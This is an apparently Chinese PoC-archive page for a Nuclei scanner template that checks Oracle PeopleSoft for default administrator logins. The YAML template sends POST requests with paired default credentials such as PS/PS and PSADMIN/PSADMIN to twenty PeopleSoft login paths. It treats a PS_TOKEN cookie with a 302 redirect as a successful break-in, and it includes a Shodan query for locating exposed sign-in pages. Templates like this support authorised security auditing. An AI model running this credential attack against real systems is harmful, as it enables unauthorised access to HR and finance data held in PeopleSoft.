---
title: 'peoplesoft-default-login: Oracle PeopleSoft - Default Login'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: Oracle PeopleSoft
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/oracle/peoplesoft-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Mi8TGmdZVe5vahAA6K2FaFVqRfcqd18L-BACw2duQ_STDP0smxPKm-5XcLpOhazhJYPpjga5mk4mv9hlxfO27uTOp3xJcybHow
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/oracle/peoplesoft-default-login.yaml
- https://www.reddit.com/r/netsec/comments/6g0qom/a_complete_list_of_default_peoplesoft_credentials/
- https://s4e.io/tools/oracle-peoplesoft-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/oracle/peoplesoft-default-login.yaml
- https://www.petefinnigan.com/default/oracle_default_passwords.htm
- https://community.oracle.com/mosc/discussion/3507571/default-passwords-for-peoplesoft-demo-images
---

# peoplesoft-default-login: Oracle PeopleSoft - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Mi8TGmdZVe5vahAA6K2FaFVqRfcqd18L-BACw2duQ_STDP0smxPKm-5XcLpOhazhJYPpjga5mk4mv9hlxfO27uTOp3xJcybHow) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Oracle PeopleSoft
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Oracle PeopleSoft contains a default admin login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: peoplesoft-default-login

info:
  name: Oracle PeopleSoft - Default Login
  author: LogicalHunter
  severity: high
  description: Oracle PeopleSoft contains a default admin login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://www.oracle.com/applications/peoplesoft/
    - https://erpscan.io/press-center/blog/peoplesoft-default-accounts/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:oracle:peoplesoft_enterprise_peopletools:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 200
    shodan-query: title:"Oracle PeopleSoft Sign-in"
    product: peoplesoft_enterprise_peopletools
    vendor: oracle
  tags: default-login,peoplesoft,oracle,fuzz,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/psc/ps/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/csperf/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/FMPRD/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/csprd/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/hcmprdfp/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/HRPRODASP/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/guest/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/CSPRD_PUB/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/LHCGWPRD_1/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/CCHIPRD_2/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/applyuth/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/HRPRD/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/CAREERS/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/heprod_5/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/saprod/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/hr857prd_er/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/CHUMPRDM/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/HR92PRD/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/cangate_1/?&cmd=login&languageCd=ENG"
      - "{{BaseURL}}/psp/ihprd/?&cmd=login&languageCd=ENG"

    body: "timezoneOffset=360&ptmode=f&ptlangcd=ENG&ptinstalledlang=ENG&userid={{username}}&pwd={{password}}&ptlangsel=ENG"

    headers:
      Content-Type: application/x-www-form-urlencoded
    attack: pitchfork
    payloads:
      username:
        - PS
        - VP1
        - PSADMIN
        - PSEM
        - PSHC
        - PSCR
        - HFG
        - PSPY
        - HHR_JPM
        - HHR_CMP
      password:
        - PS
        - VP1
        - PSADMIN
        - PSEM
        - PSHC
        - PSCR
        - HFG
        - PSPY
        - HHR_JPM
        - HHR_CMP
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'Set-Cookie: PS_TOKEN='

      - type: status
        status:
          - 302
# digest: 4a0a004730450220546317e66828cfc84d464d8dbb3cc7519005eb01a10e07246e00ab397de259b1022100caf35fcff072066b4b03123a9b423c7efcbd748e3f51454bf93aa039f40be516:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_peoplesoft-default-login-oracle-peoplesoft-default-login.yaml`](../../pocs/2025/2025_peoplesoft-default-login-oracle-peoplesoft-default-login.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/oracle/peoplesoft-default-login.yaml
- https://www.reddit.com/r/netsec/comments/6g0qom/a_complete_list_of_default_peoplesoft_credentials/
- https://s4e.io/tools/oracle-peoplesoft-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/oracle/peoplesoft-default-login.yaml
- https://www.petefinnigan.com/default/oracle_default_passwords.htm
- https://community.oracle.com/mosc/discussion/3507571/default-passwords-for-peoplesoft-demo-images
